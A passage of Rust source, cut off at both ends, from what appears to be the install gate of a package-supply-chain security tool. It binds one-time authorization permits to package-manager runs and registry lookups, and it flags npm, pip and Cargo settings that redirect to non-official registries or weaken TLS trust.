    >,
}

fn consume_exact_authorization<B, F>(
    authorization: tirith_core::task_boundary::PendingBoundaryAuthorization<B>,
    operation: &tirith_core::task_boundary::BoundaryOperation<'_>,
    consume: F,
) -> Result<
    tirith_core::task_boundary::TaskBoundaryPermit<B>,
    tirith_core::task_boundary::BoundaryAuthorizationError,
>
where
    B: tirith_core::task_boundary::BoundaryMarker,
    F: FnOnce(
        tirith_core::task_boundary::PendingBoundaryAuthorization<B>,
    ) -> Result<
        tirith_core::task_boundary::TaskBoundaryPermit<B>,
        tirith_core::task_boundary::BoundaryAuthorizationError,
    >,
{
    // Reject an operation swap BEFORE replay consumption. A valid one-time
    // authorization remains usable when an internal caller supplies bad argv.
    if !authorization.binds_operation(operation) {
        return Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalMismatch);
    }
    let permit = consume(authorization)?;
    if !permit.binds_operation(operation) {
        return Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalMismatch);
    }
    Ok(permit)
}

fn authorize_package_manager_spawn(
    prepared: PreparedPackageManagerExecution,
    program: &str,
    args: &[String],
    executable_sha256: &str,
    now: Timestamp,
) -> Result<
    tirith_core::task_boundary::TaskBoundaryPermit<
        tirith_core::task_boundary::PackageManagerExecutionBoundary,
    >,
    tirith_core::task_boundary::BoundaryAuthorizationError,
> {
    let actual_argv = InstallArgv {
        program: program.to_string(),
        args: args.to_vec(),
    };
    let actual_binding =
        InstallBoundaryBinding::from_execution(&actual_argv, Some(executable_sha256));
    let actual_operation = actual_binding.operation();
    // Check both the retained approved projection and the current spawn argv
    // before `consume_default`; neither mismatch may burn replay state.
    if !prepared
        .authorization
        .binds_operation(&prepared.binding.operation())
        || !prepared.authorization.binds_operation(&actual_operation)
    {
        return Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalMismatch);
    }
    consume_exact_authorization(prepared.authorization, &actual_operation, |authorization| {
        authorization.consume_default(now)
    })
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum RegistryRequestKind {
    Exact { version: String },
    NameOnly,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct RegistryRequestIdentity {
    ecosystem: Ecosystem,
    name: String,
    kind: RegistryRequestKind,
}

impl RegistryRequestIdentity {
    fn exact(ecosystem: Ecosystem, name: &str, version: &str) -> Self {
        Self {
            ecosystem,
            name: name.to_string(),
            kind: RegistryRequestKind::Exact {
                version: version.to_string(),
            },
        }
    }

    fn name_only(ecosystem: Ecosystem, name: &str) -> Self {
        Self {
            ecosystem,
            name: name.to_string(),
            kind: RegistryRequestKind::NameOnly,
        }
    }
}

/// Non-forgeable authorization for exactly one registry transaction. The
/// permit remains alive until this value is consumed by the only Tirith-owned
/// registry adapter; no reusable boolean authorization state survives it.
struct AuthorizedRegistrySession<'a> {
    client: &'a dyn tirith_core::registry_api::RegistryClient,
    binding: InstallBoundaryBinding,
    request: RegistryRequestIdentity,
    permit: tirith_core::task_boundary::TaskBoundaryPermit<
        tirith_core::task_boundary::PackageManagerNetworkBoundary,
    >,
}

impl<'a> AuthorizedRegistrySession<'a> {
    fn gather_api_signals_exact(
        self,
        ecosystem: Ecosystem,
        name: &str,
        version: &str,
    ) -> Result<
        (
            tirith_core::package_risk::ApiSignals,
            tirith_core::package_risk::PackageExistence,
        ),
        tirith_core::task_boundary::BoundaryAuthorizationError,
    > {
        let Self {
            client,
            binding,
            request,
            permit,
        } = self;
        let actual = RegistryRequestIdentity::exact(ecosystem, name, version);
        let operation = binding.operation();
        if actual != request {
            return Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalMismatch);
        }
        permit.authorize_effect_at(&operation, Timestamp::now())?;
        Ok(registry_api::gather_api_signals_exact(
            client, ecosystem, name, version,
        ))
    }

    fn gather_name_existence(
        self,
        ecosystem: Ecosystem,
        name: &str,
    ) -> Result<
        tirith_core::package_risk::PackageExistence,
        tirith_core::task_boundary::BoundaryAuthorizationError,
    > {
        let Self {
            client,
            binding,
            request,
            permit,
        } = self;
        let actual = RegistryRequestIdentity::name_only(ecosystem, name);
        let operation = binding.operation();
        if actual != request {
            return Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalMismatch);
        }
        permit.authorize_effect_at(&operation, Timestamp::now())?;
        Ok(registry_api::gather_name_existence(client, ecosystem, name))
    }
}

struct AuthorizedRegistryResolver<'a> {
    client: &'a dyn tirith_core::registry_api::RegistryClient,
    online: tirith_core::package_online::OnlineSignals<'a>,
    policy: &'a Policy,
    argv: InstallArgv,
    #[cfg(test)]
    authorization_attempts: std::cell::Cell<usize>,
    refusal: std::cell::RefCell<Option<tirith_core::task_boundary::BoundaryAuthorizationError>>,
}

impl<'a> AuthorizedRegistryResolver<'a> {
    fn new(
        client: &'a dyn tirith_core::registry_api::RegistryClient,
        policy: &'a Policy,
        argv: &InstallArgv,
    ) -> Self {
        #[cfg(not(test))]
        let online = tirith_core::package_online::OnlineSignals::new(policy);
        // The tests bring their own registry and must not ask the real OSV.
        #[cfg(test)]
        let online = tirith_core::package_online::OnlineSignals::with_osv(policy, |_, _, _| {
            tirith_core::osv_correlation::OsvLookupResult::verified(Vec::new())
        });
        Self {
            client,
            online,
            policy,
            argv: argv.clone(),
            #[cfg(test)]
            authorization_attempts: std::cell::Cell::new(0),
            refusal: std::cell::RefCell::new(None),
        }
    }

    fn authorize_request(
        &self,
        ecosystem: Ecosystem,
        name: &str,
        version: &str,
    ) -> Result<AuthorizedRegistrySession<'a>, tirith_core::task_boundary::BoundaryAuthorizationError>
    {
        #[cfg(test)]
        self.authorization_attempts
            .set(self.authorization_attempts.get().saturating_add(1));
        let binding =
            InstallBoundaryBinding::from_registry_request(&self.argv, ecosystem, name, version);
        let operation = binding.operation();
        let permit = prepare_local_install_authorization::<
            tirith_core::task_boundary::PackageManagerNetworkBoundary,
        >(&binding, self.policy)
        .and_then(|authorization| {
            consume_exact_authorization(authorization, &operation, |authorization| {
                authorization.consume_default(Timestamp::now())
            })
        })?;
        Ok(AuthorizedRegistrySession {
            client: self.client,
            binding,
            request: RegistryRequestIdentity::exact(ecosystem, name, version),
            permit,
        })
    }

    fn authorize_name_request(
        &self,
        ecosystem: Ecosystem,
        name: &str,
    ) -> Result<AuthorizedRegistrySession<'a>, tirith_core::task_boundary::BoundaryAuthorizationError>
    {
        #[cfg(test)]
        self.authorization_attempts
            .set(self.authorization_attempts.get().saturating_add(1));
        let binding =
            InstallBoundaryBinding::from_registry_name_request(&self.argv, ecosystem, name);
        let operation = binding.operation();
        let permit = prepare_local_install_authorization::<
            tirith_core::task_boundary::PackageManagerNetworkBoundary,
        >(&binding, self.policy)
        .and_then(|authorization| {
            consume_exact_authorization(authorization, &operation, |authorization| {
                authorization.consume_default(Timestamp::now())
            })
        })?;
        Ok(AuthorizedRegistrySession {
            client: self.client,
            binding,
            request: RegistryRequestIdentity::name_only(ecosystem, name),
            permit,
        })
    }

    fn resolve(
        &self,
        eco: Ecosystem,
        name: &str,
        version: &str,
    ) -> tirith_core::package_risk::ApiSignals {
        if self.refusal.borrow().is_some() {
            return tirith_core::package_risk::ApiSignals::unavailable(
                "registry request skipped because an earlier transaction authorization was refused",
            );
        }
        let transaction = match self.authorize_request(eco, name, version) {
            Ok(transaction) => transaction,
            Err(error) => {
                *self.refusal.borrow_mut() = Some(error);
                return tirith_core::package_risk::ApiSignals::unavailable(
                    "registry request skipped because task authorization was refused",
                );
            }
        };
        let (signals, existence) = match transaction.gather_api_signals_exact(eco, name, version) {
            Ok(result) => result,
            Err(error) => {
                *self.refusal.borrow_mut() = Some(error);
                return tirith_core::package_risk::ApiSignals::unavailable(
                    "registry request skipped because its exact authorization binding changed",
                );
            }
        };
        self.online
            .complete(eco, name, Some(version), signals, existence)
    }

    fn resolve_name(
        &self,
        ecosystem: Ecosystem,
        name: &str,
    ) -> tirith_core::package_risk::PackageExistence {
        use tirith_core::package_risk::PackageExistence;
        if self.refusal.borrow().is_some() {
            return PackageExistence::Unknown;
        }
        let transaction = match self.authorize_name_request(ecosystem, name) {
            Ok(transaction) => transaction,
            Err(error) => {
                *self.refusal.borrow_mut() = Some(error);
                return PackageExistence::Unknown;
            }
        };
        match transaction.gather_name_existence(ecosystem, name) {
            Ok(existence) => existence,
            Err(error) => {
                *self.refusal.borrow_mut() = Some(error);
                PackageExistence::Unknown
            }
        }
    }
}

fn package_registry_transition_required(
    use_online: bool,
    registry_configuration_issue: Option<&str>,
) -> bool {
    use_online && registry_configuration_issue.is_none()
}

#[allow(clippy::too_many_arguments)]
fn run_package_manager(
    manager: PackageManager,
    args: &[String],
    online: bool,
    offline: bool,
    json: bool,
    yes: bool,
    no_exec: bool,
) -> i32 {
    if args.is_empty() {
        eprintln!(
            "tirith install: no packages or arguments given for {}.",
            manager.label()
        );
        eprintln!(
            "  try: tirith install {} <package>   (e.g. tirith install {} {})",
            manager.label(),
            manager.label(),
            example_package(manager),
        );
        return 2;
    }

    // Select and fingerprint the executable before any approval is produced.
    // `--no-exec` remains a portable analysis-only operation and therefore
    // does not require the package manager to be installed on this host.
    let executable_binding = if no_exec
        || (manager.is_windows_only_runtime() && !cfg!(target_os = "windows"))
    {
        None
    } else {
        match InstallExecutableBinding::resolve(manager.program()) {
            Ok(binding) => Some(binding),
            Err(error) => {
                eprintln!(
                    "tirith install: refusing to analyze-and-run an untrusted or unresolved '{}' executable: {}",
                    manager.program(),
                    install_value_for_human(&error.to_string()),
                );
                return 2;
            }
        }
    };

    let interactive = is_terminal::is_terminal(std::io::stderr());
    let cwd_path = match std::env::current_dir() {
        Ok(path) => path,
        Err(error) => {
            eprintln!(
                "tirith install: refusing to continue without a stable current directory for source and manifest coverage: {}",
                install_value_for_human(&error.to_string()),
            );
            return 2;
        }
    };
    // Keep the OS-native path for every security-sensitive source/config and
    // manifest lookup. The display string is only for policy/engine output;
    // lossy UTF-8 conversion must never select what npm bytes are inspected.
    let cwd = Some(cwd_path.display().to_string());
    let effective_args = if manager == PackageManager::Cargo {
        match bind_cargo_output_paths(args, &cwd_path) {
            Ok(args) => args,
            Err(error) => {
                eprintln!(
                    "tirith install: refusing to continue without stable Cargo output paths: {}",
                    install_value_for_human(&error.to_string()),
                );
                return 2;
            }
        }
    } else {
        args.to_vec()
    };
    let args = effective_args.as_slice();
    // Resolve the effective online mode before preparing any network
    // authorization. Offline analysis has no registry transition to authorize.
    let use_online = online && !offline && !super::offline_env_active();
    tirith_core::audit_upload::set_offline(offline);
    let _policy_diagnostic_capture = tirith_core::policy::PolicyDiagnosticCapture::start();
    let policy = Policy::discover(cwd.as_deref());
    tirith_core::policy::freeze_captured_policy_dlp_patterns(&policy.dlp_custom_patterns);
    let output_dlp =
        tirith_core::redact::CompiledCustomPatterns::new_silent(&policy.dlp_custom_patterns);
    if !json {
        emit_install_policy_diagnostics_human(&output_dlp);
    }
    let source_binding_result = match executable_binding.as_ref() {
        Some(executable) => {
            InstallSourceBinding::capture_for_execution(manager, Some(&cwd_path), args, executable)
        }
        None => InstallSourceBinding::capture_analysis_only(manager, Some(&cwd_path), args),
    };
    let source_binding = match source_binding_result {
        Ok(binding) => binding,
        Err(error) => {
            eprintln!(
                "tirith install: refusing to analyze-and-run without a stable {} source configuration: {}",
                manager.label(),
                install_value_for_human(&error.to_string()),
            );
            return 2;
        }
    };

    // --- ANALYZE ---
    // Offline by default; `--online` opts in, `--offline` / `TIRITH_OFFLINE`
    // overrides it. The resolver degrades any registry failure to `Unavailable`.
    let http_client = HttpRegistryClient::new();
    // Source ambiguity is a transaction property, not an online-resolver
    // property. Detect it even for the default offline analysis so strict
    // policy never mistakes ambient/custom bytes for official provenance.
    let registry_configuration_issue = source_binding
        .configuration_issue()
        .map(str::to_owned)
        .or_else(|| detect_registry_configuration_issue(manager, Some(&cwd_path)));
    let will_use_registry =
        package_registry_transition_required(use_online, registry_configuration_issue.as_deref());
    let registry_resolver = will_use_registry.then(|| {
        AuthorizedRegistryResolver::new(
            &http_client,
            &policy,
            &install_txn::build_argv(manager, args),
        )
    });
    // The planner invokes this only for an exact pinned artifact. Authorization
    // preparation, replay consumption, and the actual HTTP request all happen
    // inside that invocation; merely selecting `--online` burns nothing.
    let resolver = |eco: Ecosystem, name: &str, version: &str| {
        registry_resolver
            .as_ref()
            .expect("online resolver mode requires an authorized resolver session")
            .resolve(eco, name, version)
    };
    // C13: the name-existence seam. The exact resolver above cannot answer for
    // an unpinned spec, because there is no version to bind provenance to. This
    // one answers only whether the registry claims the name exists, so a
    // plausible-looking but nonexistent package is rejected even when the
    // install is unpinned. It returns `PackageExistence` and nothing else, so
    // it structurally cannot leak latest-version provenance onto an unpinned
    // install.
    let name_existence = |eco: Ecosystem, name: &str| {
        registry_resolver
            .as_ref()
            .expect("online resolver mode requires an authorized resolver session")
            .resolve_name(eco, name)
    };
    let online_mode = if let Some(reason) = registry_configuration_issue.as_deref() {
        OnlineMode::UnverifiedSource(reason)
    } else if !use_online {
        OnlineMode::Off
    } else {
        OnlineMode::Resolver {
            exact: &resolver,
            name_only: &name_existence,
        }
    };

    let db = ThreatDb::cached();
    let plan_request = PlanRequest {
        manager,
        user_args: args,
        db: db.as_deref(),
        policy: &policy,
        cwd: cwd.clone(),
        interactive,
        online: online_mode,
    };
    let mut plan = install_txn::plan_install_with_captured_npm_manifest(
        &plan_request,
        source_binding.npm_project_manifest_gap(),
    );
    if let Some(registry_resolver) = &registry_resolver {
        let refusal = registry_resolver.refusal.borrow();
        if let Some(error) = &*refusal {
            return report_install_authorization_refusal(
                tirith_core::task_boundary::OwnedBoundary::PackageManagerNetwork,
                error,
                "any registry request",
                &output_dlp,
            );
        }
    }
    if let Some(binding) = &executable_binding {
        plan.argv.program = binding.path().display().to_string();
        plan.analysis_command = plan.argv.display();
        plan.notes.push(format!(
            "package-manager executable bound to {} (sha256={})",
            binding.path().display(),
            binding.sha256_hex(),
        ));
    }
    if matches!(
        manager,
        PackageManager::Npm | PackageManager::Pip | PackageManager::Cargo
    ) {
        plan.notes.push(format!(
            "{} ambient source state bound to sanitized official-registry settings; explicit source-changing arguments remain coverage-gated and relevant project configuration is fingerprinted until spawn",
            manager.label()
        ));
    }

    // M4 item 8 chunk 3 — stamp the caller origin before the audit write (the
    // engine doesn't know the caller's identity; the CLI does), else audit lines
    // land in the "unknown" bucket.
    plan.verdict.agent_origin = Some(tirith_core::agent_origin::resolve_cli_origin(interactive));

    // M4 item 8 chunk 3 — enforce `agent_rules.deny` on the install path, which
    // doesn't route through `post_process_verdict` (no-op on Allowed/Unspecified).
    // M4 PR #120 fix-6 (Greptile P1): mirror the bypass-skip — under `TIRITH=0`
    // the raw verdict wins and we must NOT re-Block. Pinned by
    // `install_agent_rules_deny_skipped_under_tirith_bypass_today`.
    if !plan.verdict.bypass_honored {
        tirith_core::escalation::apply_agent_rules(&mut plan.verdict, &policy);
    }

    // --- INFORM ---
    // PR #121 fix-list item 3 — JSON analysis is NOT written here; it's held so
    // analysis + outcome ship as ONE envelope `{"analysis":..,"outcome":..}`.
    // Writing it here let the child's stdout interleave between two JSON objects.
    if !json {
        print_plan_human(&plan, use_online, &output_dlp);
    }

    // Decide the gate BEFORE the audit write so a `TIRITH=0`-bypassed BLOCK is
    // recorded as bypassed. `--no-exec` never installs (no gate); its exit still
    // mirrors the verdict (0 allow, 1 block, 2 warn) so a script can branch.
    let mut prepared_execution = None;
    let mut decision = if no_exec {
        if !json {
            eprintln!(
                "tirith install: --no-exec — analysis only, '{}' was NOT run.",
                install_command_for_human_with_compiled(&plan.argv, &output_dlp),
            );
        }
        match plan.verdict.action {
            Action::Allow => ProceedDecision::Stop(0),
            Action::Block => ProceedDecision::Stop(1),
            Action::Warn | Action::WarnAck => ProceedDecision::Stop(2),
        }
    } else {
        // Prepare the owned execution authorization from the FINAL argv: this
        // includes the executable path selected and fingerprinted above, not
        // merely the package manager token the user supplied. Preparation is
        // still pure. The pending value is carried through every remaining
        // confirmation and platform/executable check and is consumed only in
        // `run_and_record`, immediately before checkpoint/spawn.
        let executable_sha256 = executable_binding
            .as_ref()
            .map(InstallExecutableBinding::sha256_hex);
        let binding =
            InstallBoundaryBinding::from_execution(&plan.argv, executable_sha256.as_deref());
        match prepare_local_install_authorization::<
            tirith_core::task_boundary::PackageManagerExecutionBoundary,
        >(&binding, &policy)
        {
            Ok(authorization) => {
                prepared_execution = Some(PreparedPackageManagerExecution {
                    binding,
                    authorization,
                });
                decide_proceed(&plan.verdict, &policy, interactive, yes, json)
            }
            Err(error) => {
                report_install_authorization_refusal(
                    binding.boundary,
                    &error,
                    "the package manager ran",
                    &output_dlp,
                );
                ProceedDecision::Stop(1)
            }
        }
    };

    // A RequireApproval outcome is not permission by itself. Reuse a real
    // warning acknowledgement/`--yes` when one occurred; otherwise request a
    // separate task-policy approval. Only then attach opaque evidence for this
    // exact execution operation. TIRITH=0 alone never counts as approval.
    if let ProceedDecision::Go = decision {
        if let Some(prepared) = prepared_execution.take() {
            if prepared.authorization.requires_approval() {
                let PreparedPackageManagerExecution {
                    binding,
                    authorization,
                } = prepared;
                let approval = confirm_package_manager_task_approval(
                    authorization.package_manager_approval_challenge(),
                    &plan.argv,
                    interactive,
                    yes,
                    json,
                    &output_dlp,
                );
                match approval
                    .and_then(|approval| authorization.with_package_manager_approval(approval))
                {
                    Ok(authorization) => {
                        prepared_execution = Some(PreparedPackageManagerExecution {
                            binding,
                            authorization,
                        });
                    }
                    Err(error) => {
                        report_install_authorization_refusal(
                            binding.boundary,
                            &error,
                            "the package manager ran",
                            &output_dlp,
                        );
                        decision = ProceedDecision::Stop(1);
                    }
                }
            } else {
                prepared_execution = Some(prepared);
            }
        }
    }

    // If the gate bypassed a BLOCK via `TIRITH=0`, stamp the verdict so the audit
    // records what happened (else it logs `bypass_honored: false`).
    if matches!(decision, ProceedDecision::Go) && plan.verdict.action == Action::Block {
        plan.verdict.bypass_requested = true;
        plan.verdict.bypass_honored = true;
    }

    // Audit regardless of the decision — the analysis happened. A failed write
    // is a non-fatal notice (a record, not a gate), not silent.
    let manager_executable_audit = executable_binding
        .as_ref()
        .map(|binding| binding.sha256_hex())
        .unwrap_or_else(|| "analysis-only".to_string());
    if let Err(e) = tirith_core::audit::log_verdict(
        &plan.verdict,
        &format!(
            "install {} [executable_sha256:{}]",
            plan.analysis_command, manager_executable_audit
        ),
        None,
        None,
        &policy.dlp_custom_patterns,
    ) {
        if !json {
            eprintln!(
                "tirith install: audit log not written (non-fatal): {}",
                tirith_core::output::sanitize_human_field_with_compiled(
                    &e.to_string(),
                    &output_dlp,
                ),
            );
        }
    }

    match decision {
        ProceedDecision::Stop(code) => {
            // JSON Stop path (Block refused, Warn declined, --no-exec): emit the
            // combined envelope with a no-outcome marker so it stays parseable.
            if json
                && !emit_combined_json(&plan, use_online, /* outcome = */ None, &output_dlp)
            {
                return 1;
            }
            code
        }
        // --- RECORD then RUN ---
        ProceedDecision::Go => {
            // M6 ch1 — Scoop is Windows-only at the real-run step; refuse to
            // invoke it elsewhere (the dry-run path above runs on every OS).
            if plan.manager.is_windows_only_runtime() && !cfg!(target_os = "windows") {
                if !json {
                    eprintln!(
                        "tirith install: refusing to run '{}' — {} is Windows-only \
                         at the real-run step. Use `--no-exec` to analyze on this OS, \
                         or run the command from a Windows host.",
                        install_command_for_human_with_compiled(&plan.argv, &output_dlp),
                        plan.manager.label(),
                    );
                } else {
                    let _ = emit_combined_json(
                        &plan,
                        use_online,
                        Some(OutcomeRecord {
                            ran: false,
                            exit_code: None,
                            checkpoint_id: None,
                            stdout: None,
                            stderr: None,
                            spawn_error: Some(format!(
                                "{} is Windows-only at the real-run step",
                                plan.manager.label()
                            )),
                        }),
                        &output_dlp,
                    );
                }
                return 2;
            }
            let Some(executable) = executable_binding.as_ref() else {
                eprintln!(
                    "tirith install: internal error: approved executable identity is unavailable"
                );
                return 2;
            };
            let Some(authorization) = prepared_execution else {
                eprintln!(
                    "tirith install: internal error: package-manager execution authorization is unavailable"
                );
                return 1;
            };
            let runner = ProcessInstallRunner {
                executable,
                source_binding: &source_binding,
                execution: std::cell::RefCell::new(Some(authorization)),
                execution_permit: std::cell::RefCell::new(None),
            };
            run_and_record(
                &plan,
                cwd.as_deref(),
                json,
                use_online,
                &runner,
                &output_dlp,
            )
        }
    }
}

/// Inspect source-selection environment and configuration before registry
/// scoring. Explicit CLI source flags are handled token-by-token in
/// `install_txn`; this catches the ambient/project configuration that the real
/// manager will also consume. Any ambiguous or custom source suppresses
/// official provenance instead of attaching it to unrelated bytes.
fn detect_registry_configuration_issue(
    manager: PackageManager,
    cwd: Option<&Path>,
) -> Option<String> {
    match manager {
        PackageManager::Npm => detect_npm_registry_configuration(cwd),
        PackageManager::Pip => detect_pip_registry_configuration(cwd),
        PackageManager::Cargo => detect_cargo_registry_configuration(cwd),
        _ => None,
    }
}

fn first_nonempty_env<'a>(names: &'a [&'a str]) -> Option<(&'a str, String)> {
    for &name in names {
        if let Ok(value) = std::env::var(name) {
            if !value.trim().is_empty() {
                return Some((name, value));
            }
        }
    }
    None
}

fn expected_registry_url(manager: PackageManager, value: &str) -> bool {
    let normalized = value.trim().trim_end_matches('/').to_ascii_lowercase();
    match manager {
        PackageManager::Npm => normalized == "https://registry.npmjs.org",
        PackageManager::Pip => normalized == "https://pypi.org/simple",
        PackageManager::Cargo => matches!(
            normalized.as_str(),
            "https://index.crates.io"
                | "sparse+https://index.crates.io"
                | "https://github.com/rust-lang/crates.io-index"
        ),
        _ => false,
    }
}

fn configuration_candidates(cwd: Option<&Path>, relative: &Path) -> Vec<PathBuf> {
    cwd.map(|cwd| configuration_candidates_for_path(cwd, relative))
        .unwrap_or_default()
}

fn configuration_candidates_for_path(root: &Path, relative: &Path) -> Vec<PathBuf> {
    root.ancestors()
        .map(|ancestor| ancestor.join(relative))
        .collect()
}

fn read_source_config(path: &Path) -> Result<Option<String>, String> {
    CapturedSourceConfig::capture(path.to_path_buf())
        .map(|(_, content)| content)
        .map_err(|error| format!("cannot inspect {}: {error}", path.display()))
}

fn detect_npm_registry_configuration(cwd: Option<&Path>) -> Option<String> {
    if let Some((name, value)) = first_nonempty_env(&["NPM_CONFIG_REGISTRY", "npm_config_registry"])
    {
        if !expected_registry_url(PackageManager::Npm, &value) {
            return Some(format!("{name} selects a non-official registry"));
        }
    }

    let mut paths = configuration_candidates(cwd, Path::new(".npmrc"));
    for name in [
        "NPM_CONFIG_USERCONFIG",
        "npm_config_userconfig",
        "NPM_CONFIG_GLOBALCONFIG",
        "npm_config_globalconfig",
    ] {
        if let Ok(path) = std::env::var(name) {
            if !path.trim().is_empty() {
                paths.push(PathBuf::from(path));
            }
        }
    }
    if let Some(home) = home::home_dir() {
        paths.push(home.join(".npmrc"));
    }
    paths.push(PathBuf::from("/etc/npmrc"));
    paths.sort();
    paths.dedup();
    for path in paths {
        let content = match read_source_config(&path) {
            Ok(Some(content)) => content,
            Ok(None) => continue,
            Err(reason) => return Some(reason),
        };
        if let Some(reason) = npm_config_source_issue(&content) {
            return Some(format!("{}: {reason}", path.display()));
        }
    }
    None
}

fn npm_config_source_issue(content: &str) -> Option<String> {
    let content = content.strip_prefix('\u{feff}').unwrap_or(content);
    for line in content.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        let Some((key, value)) = line.split_once('=') else {
            continue;
        };
        let key = npm_ini_normalize_key(key);
        let value = npm_ini_normalize_atom(value);
        if matches!(key.as_str(), "userconfig" | "globalconfig") && !value.is_empty() {
            return Some(format!(
                "{key} selects another configuration file whose effective registry is not bound"
            ));
        }
        if (matches!(key.as_str(), "proxy" | "https-proxy" | "cafile" | "ca")
            || key.starts_with("ca["))
            && !value.is_empty()
        {
            return Some(format!(
                "{key} changes the transport trust path used to fetch registry bytes"
            ));
        }
        if matches!(key.as_str(), "script-shell" | "node-options") && !value.is_empty() {
            return Some(format!(
                "{key} selects an unverified executable or startup option for install lifecycle code"
            ));
        }
        // npm's INI parser accepts quoted atoms and can strip inline comments.
        // Only an unambiguous literal true is safe here; every other spelling
        // is source-unverified instead of trying to out-parse npm comments.
        if key == "strict-ssl" && !value.eq_ignore_ascii_case("true") {
            return Some(
                "strict-ssl disables certificate validation for registry fetches".to_string(),
            );
        }
        if key == "registry" && !expected_registry_url(PackageManager::Npm, &value) {
            return Some("registry selects a non-official origin".to_string());
        }
        if key.ends_with(":registry") && !expected_registry_url(PackageManager::Npm, &value) {
            return Some(format!("scoped registry setting '{key}' is ambiguous"));
        }
    }
    None
}

fn npm_ini_normalize_atom(value: &str) -> String {
    let value = value.trim();
    if value.starts_with('"') && value.ends_with('"') {
        if let Ok(decoded) = serde_json::from_str::<String>(value) {
            return decoded.trim().to_string();
        }
    }
    if let Some(quoted) = value
        .strip_prefix('\'')
        .and_then(|value| value.strip_suffix('\''))
    {
        let quoted = quoted.trim();
        // npm strips an outer single-quoted INI atom and then feeds a remaining
        // JSON string through JSON.parse. Thus `'"strict-ssl"'` is the real
        // `strict-ssl` key, not a harmless key containing quote characters.
        if quoted.starts_with('"') && quoted.ends_with('"') {
            if let Ok(decoded) = serde_json::from_str::<String>(quoted) {
                return decoded.trim().to_string();
            }
        }
        return quoted.to_string();
    }

    // npm's bundled INI parser truncates unquoted atoms at an unescaped `#`
    // or `;`, including inside keys, and unescapes an escaped comment marker.
    let mut normalized = String::with_capacity(value.len());
    let mut escaped = false;
    for character in value.chars() {
        if escaped {
            if matches!(character, '#' | ';' | '\\') {
                normalized.push(character);
            } else {
                normalized.push('\\');
                normalized.push(character);
            }
            escaped = false;
        } else if character == '\\' {
            escaped = true;
        } else if matches!(character, '#' | ';') {
            break;
        } else {
            normalized.push(character);
        }
    }
    if escaped {
        normalized.push('\\');
    }
    normalized.trim().to_string()
}

fn npm_ini_normalize_key(value: &str) -> String {
    let mut key = npm_ini_normalize_atom(value).to_ascii_lowercase();
    // npm's bundled `ini` parser treats a trailing `[]` as array syntax and
    // exposes the underlying key. Apply repeatedly because nested array
    // suffixes are also stripped by the parser. Security comparisons and
    // scoped-registry discovery must use that effective key.
    while key.ends_with("[]") {
        key.truncate(key.len() - 2);
    }
    key
}

fn detect_pip_registry_configuration(cwd: Option<&Path>) -> Option<String> {
    if let Some((name, value)) = first_nonempty_env(&["PIP_INDEX_URL", "PIP_PYPI_URL"]) {
        if !expected_registry_url(PackageManager::Pip, &value) {
            return Some(format!("{name} selects a non-official index"));
        }
    }
    for name in ["PIP_EXTRA_INDEX_URL", "PIP_FIND_LINKS"] {
        if let Ok(value) = std::env::var(name) {
            if !value.trim().is_empty() {
                return Some(format!("{name} adds an unverified source"));
            }
        }
    }
    if std::env::var("PIP_NO_INDEX")
        .ok()
        .is_some_and(|value| !matches!(value.trim(), "" | "0" | "false" | "no"))
    {
        return Some("PIP_NO_INDEX disables the validated registry".to_string());
    }

    let mut paths = configuration_candidates(cwd, Path::new("pip.conf"));
    if let Ok(virtual_env) = std::env::var("VIRTUAL_ENV") {
        paths.push(PathBuf::from(virtual_env).join("pip.conf"));
    }
    if let Ok(explicit) = std::env::var("PIP_CONFIG_FILE") {
        let explicit = PathBuf::from(explicit);
        if explicit != Path::new(null_device_path()) {
            paths.push(explicit);
        }
    }
    if let Some(home) = home::home_dir() {
        paths.push(home.join(".config/pip/pip.conf"));
        paths.push(home.join(".pip/pip.conf"));
        paths.push(home.join("Library/Application Support/pip/pip.conf"));
    }
    if let Some(xdg_home) = std::env::var_os("XDG_CONFIG_HOME") {
        if !xdg_home.is_empty() {
            paths.push(PathBuf::from(xdg_home).join("pip/pip.conf"));
        }
    }
    if let Some(xdg_dirs) = std::env::var_os("XDG_CONFIG_DIRS") {
        for directory in std::env::split_paths(&xdg_dirs) {
            paths.push(directory.join("pip/pip.conf"));
        }
    } else {
        paths.push(PathBuf::from("/etc/xdg/pip/pip.conf"));
    }
    paths.push(PathBuf::from("/Library/Application Support/pip/pip.conf"));
    paths.push(PathBuf::from("/etc/pip.conf"));
    paths.sort();
    paths.dedup();
    for path in paths {
        let content = match read_source_config(&path) {
            Ok(Some(content)) => content,
            Ok(None) => continue,
            Err(reason) => return Some(reason),
        };
        if let Some(reason) = pip_config_source_issue(&content) {
            return Some(format!("{}: {reason}", path.display()));
        }
    }
    None
}

fn pip_config_source_issue(content: &str) -> Option<String> {
    fn setting_issue(key: &str, value: &str) -> Option<String> {
        match key {
            "index-url" if !expected_registry_url(PackageManager::Pip, value) => {
                Some("index-url selects a non-official origin".to_string())
            }
            "extra-index-url" | "find-links" if !value.trim().is_empty() => {
                Some(format!("{key} changes the effective package source"))
            }
            "no-index"
                if !matches!(
                    value.trim().to_ascii_lowercase().as_str(),
                    "" | "0" | "false" | "no"
                ) =>
            {
                Some("no-index disables the validated package source".to_string())
            }
            _ => None,
        }
    }

    fn split_setting(line: &str) -> Option<(&str, &str)> {
        let delimiter = match (line.find('='), line.find(':')) {
            (Some(equals), Some(colon)) => equals.min(colon),
            (Some(equals), None) => equals,
            (None, Some(colon)) => colon,
            (None, None) => return None,
        };
        Some((&line[..delimiter], &line[delimiter.saturating_add(1)..]))
    }

    let mut pending: Option<(String, String)> = None;
    for raw_line in content.lines() {
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
            continue;
        }
        // ConfigParser continuation lines extend the preceding value. This is
        // the documented spelling for repeatable find-links/extra-index-url
        // settings and must not disappear merely because the first line after
        // `=` is empty.
        if raw_line.starts_with(char::is_whitespace) && !trimmed.starts_with('[') {
            if let Some((_key, value)) = pending.as_mut() {
                if !value.is_empty() {
                    value.push('\n');
                }
                value.push_str(trimmed);
            }
            continue;
        }
        if let Some((key, value)) = pending.take() {
            if let Some(issue) = setting_issue(&key, &value) {
